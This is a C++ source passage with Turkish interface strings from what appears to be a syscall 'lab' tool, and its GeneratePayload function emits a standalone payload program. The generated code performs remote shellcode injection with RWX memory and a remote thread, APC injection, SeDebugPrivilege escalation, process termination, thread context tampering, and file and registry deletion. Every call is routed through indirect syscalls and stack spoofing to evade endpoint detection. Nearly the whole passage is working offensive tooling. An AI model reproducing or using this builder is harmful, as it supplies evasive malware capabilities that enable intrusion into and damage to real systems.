        // ---------------- Bilinmeyen CUSTOM_ ----------------
        else if (e.call.apiName.rfind("CUSTOM_", 0) == 0) {
            std::cout << "      [!] Bilinmeyen ozel islem: " << e.call.apiName << " (atlandi)\n";
            continue;
        }
        // ---------------- Standart syscall ----------------
        else {
            if (e.call.ssn == 0) { std::cout << "      [!] SSN yok, atlandi.\n"; continue; }
            DWORD nArgs = (DWORD)e.call.params.size();
            auto& p = e.call.params;
            if (mode == 0)
                st = IndirectSyscall::Invoke(e.call.ssn, gadget, nArgs, p[0],p[1],p[2],p[3],p[4],p[5],p[6],p[7],p[8],p[9],p[10]);
            else if (mode == 1)
                st = StackSpoofer::Invoke(e.call.ssn, gadget, nArgs, p[0],p[1],p[2],p[3],p[4],p[5],p[6],p[7],p[8],p[9],p[10]);
            else
                st = CETEnum::Invoke(e.call.ssn, gadget, nArgs, p[0],p[1],p[2],p[3],p[4],p[5],p[6],p[7],p[8],p[9],p[10]);
        }

        std::cout << "      NTSTATUS = 0x" << std::hex << (DWORD)st << std::dec
                  << (st == 0 ? "  [OK]" : "  [FAIL]") << "\n";

        if (!e.allocations.empty()) {
            std::cout << "      Buffer'lar:\n";
            for (size_t k = 0; k < e.allocations.size(); ++k) {
                char lbl[32]; std::snprintf(lbl, sizeof(lbl), "[%zu]", k);
                DumpBuffer(e.allocations[k], lbl);
            }
        }
        if (st != 0) {
            std::string q = ReadLine("      Devam? (e/h): ");
            if (toLower(q) != "e" && toLower(q) != "y") break;
        }
    }
    ReadLine("\n  [Enter]...");
}

void Menu::PanelClearQueue() {
    ShowHeader("Kuyrugu Temizle");
    std::string c = ReadLine("  Emin misin? (e/h): ");
    if (toLower(c) == "e" || toLower(c) == "y") {
        for (auto& e : m_queue) FreeQueuedEntry(e);
        m_queue.clear();
        for (PVOID b : m_sessionBuffers) std::free(b);
        m_sessionBuffers.clear();
        std::cout << "[+] Temizlendi\n";
    }
    ReadLine("  [Enter]...");
}

// ============================================================
// GeneratePayload — TÜM CUSTOM_* handler'ları
// ============================================================
void Menu::GeneratePayload() {
    ShowHeader("Payload EXE Derle");
    if (m_queue.empty()) {
        std::cout << "  [!] Kuyruk bos.\n";
        ReadLine("[Enter]...");
        return;
    }

    std::ofstream out("src/payload.cpp");
    if (!out) {
        std::cout << "[!] src/payload.cpp olusturulamadi (yetki?)\n";
        ReadLine("[Enter]...");
        return;
    }

    // ---- Başlıklar ----
    out << "#include \"SyscallResolver.hpp\"\n";
    out << "#include \"IndirectSyscall.hpp\"\n";
    out << "#include \"StackSpoofer.hpp\"\n";
    out << "#include <windows.h>\n";
    out << "#include <iostream>\n";
    out << "#include <vector>\n";
    out << "#include <string>\n";
    out << "#include <cstring>\n";
    out << "#include <cstdlib>\n\n";

    out << "#ifndef SE_DEBUG_PRIVILEGE\n#define SE_DEBUG_PRIVILEGE 20L\n#endif\n";
    out << "#ifndef SE_SHUTDOWN_PRIVILEGE\n#define SE_SHUTDOWN_PRIVILEGE 19L\n#endif\n\n";

    out << "typedef struct _FILE_DISPOSITION_INFORMATION { BOOLEAN DeleteFile; } FILE_DISPOSITION_INFORMATION, *PFILE_DISPOSITION_INFORMATION;\n";
    out << "typedef enum _PS_CREATE_STATE { PsCreateInitialState, PsCreateFailOnFileOpen, PsCreateFailOnSectionCreate, PsCreateFailExeFormat, PsCreateFailMachineMismatch, PsCreateFailExeName, PsCreateSuccess, PsCreateMaximumStates } PS_CREATE_STATE;\n";
    out << "typedef struct _PS_CREATE_INFO { SIZE_T Size; PS_CREATE_STATE State; union { struct { ULONG InitFlags; ULONG AdditionalFileAccess; } InitState; struct { NTSTATUS FailReason; } FailState; struct { PVOID OutputFlags; HANDLE FileHandle; HANDLE SectionHandle; } SuccessState; }; } PS_CREATE_INFO, *PPS_CREATE_INFO;\n\n";

    // ---- Yardımcı fonksiyonlar (emit) ----
    out << "static PVOID gGadget = nullptr;\n";
    out << "static HANDLE __OpenProc(DWORD pid, ACCESS_MASK access) {\n";
    out << "    if (pid == 0 || pid == (DWORD)-1) return GetCurrentProcess();\n";
    out << "    CLIENT_ID cid = { (HANDLE)(ULONG_PTR)pid, nullptr };\n";
    out << "    OBJECT_ATTRIBUTES oa; InitializeObjectAttributes(&oa, nullptr, 0, nullptr, nullptr);\n";
    out << "    HANDLE h = nullptr;\n";
    out << "    if (SyscallLab::StackSpoofer::Invoke(SyscallLab::SyscallResolver::Instance().Resolve(\"NtOpenProcess\"), gGadget, 4, (ULONG_PTR)&h, (ULONG_PTR)access, (ULONG_PTR)&oa, (ULONG_PTR)&cid) != 0) return nullptr;\n";
    out << "    return h;\n";
    out << "}\n";
    out << "static HANDLE __OpenThread(DWORD tid, ACCESS_MASK access) {\n";
    out << "    CLIENT_ID cid = { nullptr, (HANDLE)(ULONG_PTR)tid };\n";
    out << "    OBJECT_ATTRIBUTES oa; InitializeObjectAttributes(&oa, nullptr, 0, nullptr, nullptr);\n";
    out << "    HANDLE h = nullptr;\n";
    out << "    if (SyscallLab::StackSpoofer::Invoke(SyscallLab::SyscallResolver::Instance().Resolve(\"NtOpenThread\"), gGadget, 4, (ULONG_PTR)&h, (ULONG_PTR)access, (ULONG_PTR)&oa, (ULONG_PTR)&cid) != 0) return nullptr;\n";
    out << "    return h;\n";
    out << "}\n";
    out << "static void __Close(HANDLE h) {\n";
    out << "    if (h && h != (HANDLE)-1 && h != GetCurrentProcess())\n";
    out << "        SyscallLab::StackSpoofer::Invoke(SyscallLab::SyscallResolver::Instance().Resolve(\"NtClose\"), gGadget, 1, (ULONG_PTR)h);\n";
    out << "}\n";
    out << "static NTSTATUS __EnablePriv(ULONG luid) {\n";
    out << "    HANDLE hT = nullptr;\n";
    out << "    NTSTATUS st = SyscallLab::StackSpoofer::Invoke(SyscallLab::SyscallResolver::Instance().Resolve(\"NtOpenProcessToken\"), gGadget, 3, (ULONG_PTR)GetCurrentProcess(), (ULONG_PTR)(TOKEN_ADJUST_PRIVILEGES|TOKEN_QUERY), (ULONG_PTR)&hT);\n";
    out << "    if (st != 0 || !hT) return st;\n";
    out << "    struct { ULONG PrivilegeCount; LUID_AND_ATTRIBUTES Privs[1]; } tp = {};\n";
    out << "    tp.PrivilegeCount = 1;\n";
    out << "    tp.Privs[0].Luid.LowPart = luid; tp.Privs[0].Luid.HighPart = 0;\n";
    out << "    tp.Privs[0].Attributes = SE_PRIVILEGE_ENABLED;\n";
    out << "    ULONG rl = 0;\n";
    out << "    st = SyscallLab::StackSpoofer::Invoke(SyscallLab::SyscallResolver::Instance().Resolve(\"NtAdjustPrivilegesToken\"), gGadget, 6, (ULONG_PTR)hT, FALSE, (ULONG_PTR)&tp, (ULONG_PTR)sizeof(tp), 0, (ULONG_PTR)&rl);\n";
    out << "    __Close(hT); return st;\n";
    out << "}\n\n";

    out << "int main() {\n";
    out << "    if (!SyscallLab::SyscallResolver::Instance().Initialize()) return 1;\n";
    out << "    SyscallLab::StackSpoofer::Initialize();\n";
    out << "    gGadget = SyscallLab::SyscallResolver::Instance().GetSyscallGadget();\n";
    out << "    std::cout << \"[+] Payload started: " << m_queue.size() << " actions\\n\";\n\n";

    for (size_t i = 0; i < m_queue.size(); ++i) {
        auto& e = m_queue[i];
        auto RV = [&](size_t k) -> std::string { return k < e.call.rawInputs.size() ? e.call.rawInputs[k] : ""; };
        out << "    // --- " << (i + 1) << ": " << e.call.apiName << " ---\n";

        // ---------- CUSTOM_CREATE_PROCESS ----------
        if (e.call.apiName == "CUSTOM_CREATE_PROCESS") {
            std::string path = e.call.rawInputs.empty() ? "" : StripQuotes(e.call.rawInputs[0]);
            out << "    {\n";
            out << "        std::wstring wPath = L\"" << EscapeForCPP(path) << "\";\n";
            out << "        UNICODE_STRING uPath, uCmd;\n";
            out << "        uPath.Buffer = (PWSTR)wPath.c_str();\n";
            out << "        uPath.Length = uPath.MaximumLength = (USHORT)(wPath.length()*sizeof(wchar_t));\n";
            out << "        uCmd = uPath;\n";
            out << "        typedef NTSTATUS(NTAPI* pRtlCreateProcessParametersEx)(PRTL_USER_PROCESS_PARAMETERS*, PUNICODE_STRING, PUNICODE_STRING, PUNICODE_STRING, PUNICODE_STRING, PVOID, PUNICODE_STRING, PUNICODE_STRING, PUNICODE_STRING, PUNICODE_STRING, ULONG);\n";
            out << "        auto RtlCreateProcessParametersEx = (pRtlCreateProcessParametersEx)GetProcAddress(GetModuleHandleA(\"ntdll.dll\"), \"RtlCreateProcessParametersEx\");\n";
            out << "        PRTL_USER_PROCESS_PARAMETERS pParams = nullptr;\n";
            out << "        if (RtlCreateProcessParametersEx) RtlCreateProcessParametersEx(&pParams, &uPath, nullptr, nullptr, &uCmd, nullptr, nullptr, nullptr, nullptr, nullptr, 0);\n";
            out << "        PS_CREATE_INFO ci = {}; ci.Size = sizeof(ci); ci.State = PsCreateInitialState;\n";
            out << "        HANDLE hP = nullptr, hT = nullptr;\n";
            out << "        NTSTATUS st = SyscallLab::StackSpoofer::Invoke(SyscallLab::SyscallResolver::Instance().Resolve(\"NtCreateUserProcess\"), gGadget, 11, (ULONG_PTR)&hP, (ULONG_PTR)&hT, (ULONG_PTR)PROCESS_ALL_ACCESS, (ULONG_PTR)THREAD_ALL_ACCESS, (ULONG_PTR)nullptr, (ULONG_PTR)nullptr, 0, 0, (ULONG_PTR)pParams, (ULONG_PTR)&ci, 0);\n";
            out << "        typedef VOID(NTAPI* pRtlDestroyProcessParameters)(PRTL_USER_PROCESS_PARAMETERS);\n";
            out << "        auto RtlDestroyProcessParameters = (pRtlDestroyProcessParameters)GetProcAddress(GetModuleHandleA(\"ntdll.dll\"), \"RtlDestroyProcessParameters\");\n";
            out << "        if (RtlDestroyProcessParameters && pParams) RtlDestroyProcessParameters(pParams);\n";
            out << "        if (hP) __Close(hP); if (hT) __Close(hT);\n";
            out << "        std::cout << \"  -> CREATE_PROCESS: \" << (st == 0 ? \"[OK]\" : \"[FAIL]\") << \"\\n\";\n";
            out << "    }\n\n";
        }
        // ---------- CUSTOM_OPEN_PROCESS ----------
        else if (e.call.apiName == "CUSTOM_OPEN_PROCESS") {
            out << "    {\n";
            out << "        HANDLE h = __OpenProc((DWORD)(" << (RV(0).empty() ? "0" : RV(0)) << "), (ACCESS_MASK)(" << (RV(1).empty() ? "PROCESS_ALL_ACCESS" : RV(1)) << "));\n";
            out << "        if (h) { std::cout << \"  -> OPEN_PROCESS: OK (\" << (PVOID)h << \")\\n\"; __Close(h); } else std::cout << \"  -> OPEN_PROCESS: FAIL\\n\";\n";
            out << "    }\n\n";
        }
        // ---------- CUSTOM_TERMINATE_PROCESS ----------
        else if (e.call.apiName == "CUSTOM_TERMINATE_PROCESS") {
            out << "    {\n";
            out << "        HANDLE h = __OpenProc((DWORD)(" << (RV(0).empty() ? "0" : RV(0)) << "), PROCESS_TERMINATE);\n";
            out << "        NTSTATUS st = 0;\n";
            out << "        if (h) { st = SyscallLab::StackSpoofer::Invoke(SyscallLab::SyscallResolver::Instance().Resolve(\"NtTerminateProcess\"), gGadget, 2, (ULONG_PTR)h, (ULONG_PTR)(NTSTATUS)(" << (RV(1).empty() ? "0" : RV(1)) << ")); __Close(h); }\n";
            out << "        std::cout << \"  -> TERMINATE_PROCESS: \" << (st == 0 ? \"[OK]\" : \"[FAIL]\") << \"\\n\";\n";
            out << "    }\n\n";
        }
        // ---------- CUSTOM_SUSPEND_PROCESS / RESUME ----------
        else if (e.call.apiName == "CUSTOM_SUSPEND_PROCESS" || e.call.apiName == "CUSTOM_RESUME_PROCESS") {
            bool isSusp = (e.call.apiName == "CUSTOM_SUSPEND_PROCESS");
            out << "    {\n";
            out << "        HANDLE h = __OpenProc((DWORD)(" << (RV(0).empty() ? "0" : RV(0)) << "), PROCESS_SUSPEND_RESUME);\n";
            out << "        NTSTATUS st = 0;\n";
            out << "        if (h) { st = SyscallLab::StackSpoofer::Invoke(SyscallLab::SyscallResolver::Instance().Resolve(\"" << (isSusp ? "NtSuspendProcess" : "NtResumeProcess") << "\"), gGadget, 1, (ULONG_PTR)h); __Close(h); }\n";
            out << "        std::cout << \"  -> " << (isSusp ? "SUSPEND" : "RESUME") << "_PROCESS: \" << (st == 0 ? \"[OK]\" : \"[FAIL]\") << \"\\n\";\n";
            out << "    }\n\n";
        }
        // ---------- CUSTOM_QUERY_PROCESS_INFO ----------
        else if (e.call.apiName == "CUSTOM_QUERY_PROCESS_INFO") {
            out << "    {\n";
            out << "        HANDLE h = __OpenProc((DWORD)(" << (RV(0).empty() ? "0" : RV(0)) << "), PROCESS_QUERY_INFORMATION | PROCESS_VM_READ);\n";
            out << "        NTSTATUS st = 0;\n";
            out << "        if (h) { BYTE buf[256] = {}; ULONG rl = 0;\n";
            out << "            st = SyscallLab::StackSpoofer::Invoke(SyscallLab::SyscallResolver::Instance().Resolve(\"NtQueryInformationProcess\"), gGadget, 5, (ULONG_PTR)h, (ULONG_PTR)(" << (RV(1).empty() ? "0" : RV(1)) << "), (ULONG_PTR)buf, (ULONG_PTR)sizeof(buf), (ULONG_PTR)&rl); __Close(h); }\n";
            out << "        std::cout << \"  -> QUERY_PROCESS_INFO: \" << (st == 0 ? \"[OK]\" : \"[FAIL]\") << \"\\n\";\n";
            out << "    }\n\n";
        }
        // ---------- CUSTOM_SET_PROCESS_INFO ----------
        else if (e.call.apiName == "CUSTOM_SET_PROCESS_INFO") {
            std::vector<BYTE> data; ParseHexBytes(RV(2), data);
            out << "    {\n";
            out << "        HANDLE h = __OpenProc((DWORD)(" << (RV(0).empty() ? "0" : RV(0)) << "), PROCESS_SET_INFORMATION);\n";
            out << "        NTSTATUS st = 0;\n";
            out << "        if (h) {\n";
            if (!data.empty()) {
                out << "            static const unsigned char d[] = {";
                for (size_t k = 0; k < data.size(); ++k) {
                    if (k) out << ",";
                    char hbuf[8]; std::snprintf(hbuf, sizeof(hbuf), "0x%02X", data[k]); out << hbuf;
                }
                out << "};\n";
                out << "            st = SyscallLab::StackSpoofer::Invoke(SyscallLab::SyscallResolver::Instance().Resolve(\"NtSetInformationProcess\"), gGadget, 4, (ULONG_PTR)h, (ULONG_PTR)(" << (RV(1).empty() ? "0" : RV(1)) << "), (ULONG_PTR)d, (ULONG_PTR)" << data.size() << ");\n";
            }
            out << "            __Close(h); }\n";
            out << "        std::cout << \"  -> SET_PROCESS_INFO: \" << (st == 0 ? \"[OK]\" : \"[FAIL]\") << \"\\n\";\n";
            out << "    }\n\n";
        }
        // ---------- CUSTOM_DEBUG_PROCESS ----------
        else if (e.call.apiName == "CUSTOM_DEBUG_PROCESS") {
            out << "    {\n";
            out << "        __EnablePriv(SE_DEBUG_PRIVILEGE);\n";
            out << "        HANDLE h = __OpenProc((DWORD)(" << (RV(0).empty() ? "0" : RV(0)) << "), PROCESS_ALL_ACCESS);\n";
            out << "        NTSTATUS st = 0;\n";
            out << "        if (h) { st = SyscallLab::StackSpoofer::Invoke(SyscallLab::SyscallResolver::Instance().Resolve(\"NtDebugActiveProcess\"), gGadget, 2, (ULONG_PTR)h, 0); __Close(h); }\n";
            out << "        std::cout << \"  -> DEBUG_PROCESS: \" << (st == 0 ? \"[OK]\" : \"[FAIL]\") << \"\\n\";\n";
            out << "    }\n\n";
        }
        // ---------- CUSTOM_INJECT_SHELLCODE ----------
        else if (e.call.apiName == "CUSTOM_INJECT_SHELLCODE") {
            std::string pidStr = RV(0); std::string hexStr = RV(1);
            out << "    {\n";
            out << "        DWORD pid = (DWORD)(" << (pidStr.empty() ? "0" : pidStr) << ");\n";
            out << "        std::string hexStr = \"" << EscapeForCPP(hexStr) << "\";\n";
            out << "        std::vector<BYTE> shellcode;\n";
            out << "        for (size_t k = 0; k + 1 < hexStr.length(); k += 2) shellcode.push_back((BYTE)strtol(hexStr.substr(k, 2).c_str(), NULL, 16));\n";
            out << "        HANDLE hProc = __OpenProc(pid, PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ | PROCESS_CREATE_THREAD | PROCESS_QUERY_INFORMATION);\n";
            out << "        NTSTATUS st = 0;\n";
            out << "        if (hProc) {\n";
            out << "            PVOID base = nullptr; SIZE_T size = shellcode.size();\n";
            out << "            st = SyscallLab::StackSpoofer::Invoke(SyscallLab::SyscallResolver::Instance().Resolve(\"NtAllocateVirtualMemory\"), gGadget, 6, (ULONG_PTR)hProc, (ULONG_PTR)&base, 0, (ULONG_PTR)&size, MEM_COMMIT|MEM_RESERVE, PAGE_EXECUTE_READWRITE);\n";
            out << "            if (st == 0) { SIZE_T wr = 0;\n";
            out << "                st = SyscallLab::StackSpoofer::Invoke(SyscallLab::SyscallResolver::Instance().Resolve(\"NtWriteVirtualMemory\"), gGadget, 5, (ULONG_PTR)hProc, (ULONG_PTR)base, (ULONG_PTR)shellcode.data(), (ULONG_PTR)shellcode.size(), (ULONG_PTR)&wr);\n";
            out << "                if (st == 0) { HANDLE hT = nullptr;\n";
            out << "                    st = SyscallLab::StackSpoofer::Invoke(SyscallLab::SyscallResolver::Instance().Resolve(\"NtCreateThreadEx\"), gGadget, 11, (ULONG_PTR)&hT, (ULONG_PTR)THREAD_ALL_ACCESS, 0, (ULONG_PTR)hProc, (ULONG_PTR)base, 0, 0, 0, 0, 0, 0);\n";
            out << "                    if (hT) __Close(hT); } }\n";
            out << "            __Close(hProc); }\n";
            out << "        std::cout << \"  -> INJECT_SHELLCODE: \" << (st == 0 ? \"[OK]\" : \"[FAIL]\") << \"\\n\";\n";
            out << "    }\n\n";
        }
        // ---------- CUSTOM_APC_INJECTION ----------
        else if (e.call.apiName == "CUSTOM_APC_INJECTION") {
            out << "    {\n";
            out << "        DWORD tid = (DWORD)(" << (RV(0).empty() ? "0" : RV(0)) << ");\n";
            out << "        ULONG_PTR apcAddr = (ULONG_PTR)(" << (RV(1).empty() ? "0" : RV(1)) << ");\n";
            out << "        HANDLE hT = __OpenThread(tid, THREAD_SET_CONTEXT | THREAD_GET_CONTEXT | THREAD_SUSPEND_RESUME);\n";
            out << "        NTSTATUS st = 0;\n";
            out << "        if (hT) { st = SyscallLab::StackSpoofer::Invoke(SyscallLab::SyscallResolver::Instance().Resolve(\"NtQueueApcThread\"), gGadget, 5, (ULONG_PTR)hT, apcAddr, 0, 0, 0); __Close(hT); }\n";
            out << "        std::cout << \"  -> APC_INJECTION: \" << (st == 0 ? \"[OK]\" : \"[FAIL]\") << \"\\n\";\n";
            out << "    }\n\n";
        }
        // ---------- CUSTOM_SUSPEND_THREAD / RESUME / ALERT_RESUME ----------
        else if (e.call.apiName == "CUSTOM_SUSPEND_THREAD" ||
                 e.call.apiName == "CUSTOM_RESUME_THREAD"  ||
                 e.call.apiName == "CUSTOM_ALERT_RESUME_THREAD") {
            const char* fn = (e.call.apiName == "CUSTOM_SUSPEND_THREAD") ? "NtSuspendThread" :
                             (e.call.apiName == "CUSTOM_RESUME_THREAD")  ? "NtResumeThread"  : "NtAlertResumeThread";
            const char* label = (e.call.apiName == "CUSTOM_SUSPEND_THREAD") ? "SUSPEND_THREAD" :
                                (e.call.apiName == "CUSTOM_RESUME_THREAD")  ? "RESUME_THREAD"  : "ALERT_RESUME_THREAD";
            out << "    {\n";
            out << "        HANDLE hT = __OpenThread((DWORD)(" << (RV(0).empty() ? "0" : RV(0)) << "), THREAD_SUSPEND_RESUME);\n";
            out << "        NTSTATUS st = 0;\n";
            out << "        if (hT) { ULONG prev = 0; st = SyscallLab::StackSpoofer::Invoke(SyscallLab::SyscallResolver::Instance().Resolve(\"" << fn << "\"), gGadget, 2, (ULONG_PTR)hT, (ULONG_PTR)&prev); __Close(hT); }\n";
            out << "        std::cout << \"  -> " << label << ": \" << (st == 0 ? \"[OK]\" : \"[FAIL]\") << \"\\n\";\n";
            out << "    }\n\n";
        }
        // ---------- CUSTOM_GET_THREAD_CONTEXT / SET ----------
        else if (e.call.apiName == "CUSTOM_GET_THREAD_CONTEXT" || e.call.apiName == "CUSTOM_SET_THREAD_CONTEXT") {
            bool isGet = (e.call.apiName == "CUSTOM_GET_THREAD_CONTEXT");
            out << "    {\n";
            out << "        HANDLE hT = __OpenThread((DWORD)(" << (RV(0).empty() ? "0" : RV(0)) << "), " << (isGet ? "THREAD_GET_CONTEXT" : "THREAD_SET_CONTEXT") << ");\n";
            out << "        NTSTATUS st = 0;\n";
            out << "        if (hT) { CONTEXT ctx = {}; ctx.ContextFlags = CONTEXT_FULL; st = SyscallLab::StackSpoofer::Invoke(SyscallLab::SyscallResolver::Instance().Resolve(\"" << (isGet ? "NtGetContextThread" : "NtSetContextThread") << "\"), gGadget, 2, (ULONG_PTR)hT, (ULONG_PTR)&ctx); __Close(hT); }\n";
            out << "        std::cout << \"  -> " << (isGet ? "GET" : "SET") << "_THREAD_CONTEXT: \" << (st == 0 ? \"[OK]\" : \"[FAIL]\") << \"\\n\";\n";
            out << "    }\n\n";
        }
        // ---------- CUSTOM_ALLOC_MEM ----------
        else if (e.call.apiName == "CUSTOM_ALLOC_MEM") {
            out << "    {\n";
            out << "        HANDLE h = __OpenProc((DWORD)(" << (RV(0).empty() ? "0" : RV(0)) << "), PROCESS_VM_OPERATION | PROCESS_VM_READ | PROCESS_VM_WRITE | PROCESS_QUERY_INFORMATION);\n";
            out << "        NTSTATUS st = 0;\n";
            out << "        if (h) { PVOID base = nullptr; SIZE_T sz = (SIZE_T)(" << (RV(1).empty() ? "0x1000" : RV(1)) << ");\n";
            out << "            st = SyscallLab::StackSpoofer::Invoke(SyscallLab::SyscallResolver::Instance().Resolve(\"NtAllocateVirtualMemory\"), gGadget, 6, (ULONG_PTR)h, (ULONG_PTR)&base, 0, (ULONG_PTR)&sz, MEM_COMMIT|MEM_RESERVE, (ULONG)(" << (RV(2).empty() ? "PAGE_READWRITE" : RV(2)) << "));\n";
            out << "            if (st == 0) std::cout << \"      base=0x\" << std::hex << (ULONG_PTR)base << std::dec << \"\\n\";\n";
            out << "            __Close(h); }\n";
            out << "        std::cout << \"  -> ALLOC_MEM: \" << (st == 0 ? \"[OK]\" : \"[FAIL]\") << \"\\n\";\n";
            out << "    }\n\n";
        }
        // ---------- CUSTOM_PROTECT_MEM ----------
        else if (e.call.apiName == "CUSTOM_PROTECT_MEM") {
            out << "    {\n";
            out << "        HANDLE h = __OpenProc((DWORD)(" << (RV(0).empty() ? "0" : RV(0)) << "), PROCESS_VM_OPERATION | PROCESS_QUERY_INFORMATION);\n";
            out << "        NTSTATUS st = 0;\n";
            out << "        if (h) { ULONG_PTR addr = (ULONG_PTR)(" << (RV(1).empty() ? "0" : RV(1)) << "); SIZE_T sz = (SIZE_T)(" << (RV(2).empty() ? "0x1000" : RV(2)) << "); ULONG old = 0;\n";
            out << "            st = SyscallLab::StackSpoofer::Invoke(SyscallLab::SyscallResolver::Instance().Resolve(\"NtProtectVirtualMemory\"), gGadget, 5, (ULONG_PTR)h, (ULONG_PTR)&addr, (ULONG_PTR)&sz, (ULONG)(" << (RV(3).empty() ? "PAGE_READWRITE" : RV(3)) << "), (ULONG_PTR)&old);\n";
            out << "            __Close(h); }\n";
            out << "        std::cout << \"  -> PROTECT_MEM: \" << (st == 0 ? \"[OK]\" : \"[FAIL]\") << \"\\n\";\n";
            out << "    }\n\n";
        }
        // ---------- CUSTOM_READ_MEM ----------
        else if (e.call.apiName == "CUSTOM_READ_MEM") {
            out << "    {\n";
            out << "        HANDLE h = __OpenProc((DWORD)(" << (RV(0).empty() ? "0" : RV(0)) << "), PROCESS_VM_READ | PROCESS_QUERY_INFORMATION);\n";
            out << "        NTSTATUS st = 0;\n";
            out << "        if (h) { ULONG_PTR addr = (ULONG_PTR)(" << (RV(1).empty() ? "0" : RV(1)) << "); SIZE_T sz = (SIZE_T)(" << (RV(2).empty() ? "0x100" : RV(2)) << ");\n";
            out << "            std::vector<BYTE> buf(sz, 0); SIZE_T br = 0;\n";
            out << "            st = SyscallLab::StackSpoofer::Invoke(SyscallLab::SyscallResolver::Instance().Resolve(\"NtReadVirtualMemory\"), gGadget, 5, (ULONG_PTR)h, addr, (ULONG_PTR)buf.data(), (ULONG_PTR)sz, (ULONG_PTR)&br);\n";
            out << "            __Close(h); }\n";
            out << "        std::cout << \"  -> READ_MEM: \" << (st == 0 ? \"[OK]\" : \"[FAIL]\") << \"\\n\";\n";
            out << "    }\n\n";
        }
        // ---------- CUSTOM_WRITE_MEM ----------
        else if (e.call.apiName == "CUSTOM_WRITE_MEM") {
            std::vector<BYTE> data; ParseHexBytes(RV(2), data);
            out << "    {\n";
            out << "        HANDLE h = __OpenProc((DWORD)(" << (RV(0).empty() ? "0" : RV(0)) << "), PROCESS_VM_WRITE | PROCESS_VM_OPERATION | PROCESS_QUERY_INFORMATION);\n";
            out << "        NTSTATUS st = 0;\n";
            out << "        if (h) {\n";
            if (!data.empty()) {
                out << "            static const unsigned char d[] = {";
                for (size_t k = 0; k < data.size(); ++k) {
                    if (k) out << ",";
                    char hbuf[8]; std::snprintf(hbuf, sizeof(hbuf), "0x%02X", data[k]); out << hbuf;
                }
                out << "};\n";
                out << "            ULONG_PTR addr = (ULONG_PTR)(" << (RV(1).empty() ? "0" : RV(1)) << "); SIZE_T bw = 0;\n";
                out << "            st = SyscallLab::StackSpoofer::Invoke(SyscallLab::SyscallResolver::Instance().Resolve(\"NtWriteVirtualMemory\"), gGadget, 5, (ULONG_PTR)h, addr, (ULONG_PTR)d, (ULONG_PTR)" << data.size() << ", (ULONG_PTR)&bw);\n";
            }
            out << "            __Close(h); }\n";
            out << "        std::cout << \"  -> WRITE_MEM: \" << (st == 0 ? \"[OK]\" : \"[FAIL]\") << \"\\n\";\n";
            out << "    }\n\n";
        }
        // ---------- CUSTOM_QUERY_MEM ----------
        else if (e.call.apiName == "CUSTOM_QUERY_MEM") {
            out << "    {\n";
            out << "        HANDLE h = __OpenProc((DWORD)(" << (RV(0).empty() ? "0" : RV(0)) << "), PROCESS_QUERY_INFORMATION | PROCESS_VM_READ);\n";
            out << "        NTSTATUS st = 0;\n";
            out << "        if (h) { BYTE buf[0x30] = {}; SIZE_T rl = 0;\n";
            out << "            st = SyscallLab::StackSpoofer::Invoke(SyscallLab::SyscallResolver::Instance().Resolve(\"NtQueryVirtualMemory\"), gGadget, 6, (ULONG_PTR)h, (ULONG_PTR)(" << (RV(1).empty() ? "0" : RV(1)) << "), 0, (ULONG_PTR)buf, (ULONG_PTR)sizeof(buf), (ULONG_PTR)&rl);\n";
            out << "            __Close(h); }\n";
            out << "        std::cout << \"  -> QUERY_MEM: \" << (st == 0 ? \"[OK]\" : \"[FAIL]\") << \"\\n\";\n";
            out << "    }\n\n";
        }
        // ---------- CUSTOM_DELETE_FILE ----------
        else if (e.call.apiName == "CUSTOM_DELETE_FILE") {
            std::string path = RV(0);
            std::wstring wPath = ToWideUtf8(StripQuotes(path));
            std::wstring ntPath = BuildNtFilePath(wPath);
            out << "    {\n";
            out << "        std::wstring ntPath = L\"" << EscapeForCPPW(ntPath) << "\";\n";
            out << "        UNICODE_STRING uPath;\n";
            out << "        uPath.Buffer = (PWSTR)ntPath.c_str(); uPath.Length = uPath.MaximumLength = (USHORT)(ntPath.length()*sizeof(wchar_t));\n";
            out << "        OBJECT_ATTRIBUTES oa; InitializeObjectAttributes(&oa, &uPath, OBJ_CASE_INSENSITIVE, nullptr, nullptr);\n";
            out << "        IO_STATUS_BLOCK iosb = {}; HANDLE hFile = nullptr;\n";
            out << "        NTSTATUS st = SyscallLab::StackSpoofer::Invoke(SyscallLab::SyscallResolver::Instance().Resolve(\"NtOpenFile\"), gGadget, 6, (ULONG_PTR)&hFile, DELETE | SYNCHRONIZE, (ULONG_PTR)&oa, (ULONG_PTR)&iosb, (ULONG_PTR)(FILE_SHARE_READ|FILE_SHARE_WRITE|FILE_SHARE_DELETE), (ULONG_PTR)(FILE_NON_DIRECTORY_FILE|FILE_SYNCHRONOUS_IO_NONALERT));\n";
            out << "        if (st == 0) { FILE_DISPOSITION_INFORMATION fdi = { TRUE };\n";
            out << "            st = SyscallLab::StackSpoofer::Invoke(SyscallLab::SyscallResolver::Instance().Resolve(\"NtSetInformationFile\"), gGadget, 5, (ULONG_PTR)hFile, (ULONG_PTR)&iosb, (ULONG_PTR)&fdi, (ULONG_PTR)sizeof(fdi), (ULONG_PTR)13);\n";
            out << "            __Close(hFile); }\n";
            out << "        std::cout << \"  -> DELETE_FILE: \" << (st == 0 ? \"[OK]\" : \"[FAIL]\") << \"\\n\";\n";
            out << "    }\n\n";
        }
        // ---------- CUSTOM_DELETE_KEY ----------
        else if (e.call.apiName == "CUSTOM_DELETE_KEY") {
            std::string keyPath = RV(0);
            std::wstring wKey = ToWideUtf8(StripQuotes(keyPath));
            std::wstring ntKey = BuildNtRegPath(wKey);
            out << "    {\n";
            out << "        std::wstring ntKey = L\"" << EscapeForCPPW(ntKey) << "\";\n";
            out << "        UNICODE_STRING uKey;\n";
            out << "        uKey.Buffer = (PWSTR)ntKey.c_str(); uKey.Length = uKey.MaximumLength = (USHORT)(ntKey.length()*sizeof(wchar_t));\n";
            out << "        OBJECT_ATTRIBUTES oa; InitializeObjectAttributes(&oa, &uKey, OBJ_CASE_INSENSITIVE, nullptr, nullptr);\n";
            out << "        HANDLE hKey = nullptr;\n";
            out << "        NTSTATUS st = SyscallLab::StackSpoofer::Invoke(SyscallLab::SyscallResolver::Instance().Resolve(\"NtOpenKey\"), gGadget, 3, (ULONG_PTR)&hKey, DELETE, (ULONG_PTR)&oa);\n";
            out << "        if (st == 0) { st = SyscallLab::StackSpoofer::Invoke(SyscallLab::SyscallResolver::Instance().Resolve(\"NtDeleteKey\"), gGadget, 1, (ULONG_PTR)hKey); __Close(hKey); }\n";
            out << "        std::cout << \"  -> DELETE_KEY: \" << (st == 0 ? \"[OK]\" : \"[FAIL]\") << \"\\n\";\n";
